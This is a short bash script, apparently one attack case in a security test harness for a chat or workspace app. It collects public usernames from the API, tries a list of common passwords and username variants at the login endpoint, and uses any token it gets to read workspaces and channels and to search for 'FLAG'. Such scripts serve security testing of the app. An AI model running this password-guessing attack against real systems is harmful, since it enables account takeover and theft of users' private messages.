#!/usr/bin/env bash
# Attack: guess passwords.
#
# The app allows unlimited login attempts and usernames are public
# (GET /api/users/{id}). The outsider does not know anyone's password. It
# collects the usernames the API shows and tries a short list of the most
# common passwords, plus the username itself, for each account. Any account
# that opens is used to read what that user can see. A user with a strong
# password is not affected.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider)
names=$(recon "$t" | python3 -c '
import sys, json
seen = set()
def walk(o):
    if isinstance(o, dict):
        u = o.get("username")
        if isinstance(u, str) and u not in seen: seen.add(u); print(u)
        for v in o.values(): walk(v)
    elif isinstance(o, list):
        for x in o: walk(x)
for line in sys.stdin:
    try: walk(json.loads(line))
    except Exception: pass' | grep -v '^rt[0-9]' | head -40)
chs=$(channel_ids "$t")
for u in $names; do
  for p in password password1 password123 12345678 123456789 qwertyui letmein1 changeme "$u" "${u}123" "${u}1234"; do
    v=$(api "" POST /api/auth/login "{\"username\":\"$u\",\"password\":\"$p\"}" | python3 -c 'import sys,json
try: print(json.load(sys.stdin).get("token") or "")
except Exception: print("")')
    [ -z "$v" ] && continue
    api "$v" GET /api/workspaces
    for c in $chs; do read_channel "$v" "$c"; done
    pages "$v" "/api/search?q=FLAG"
    break
  done
done | flags
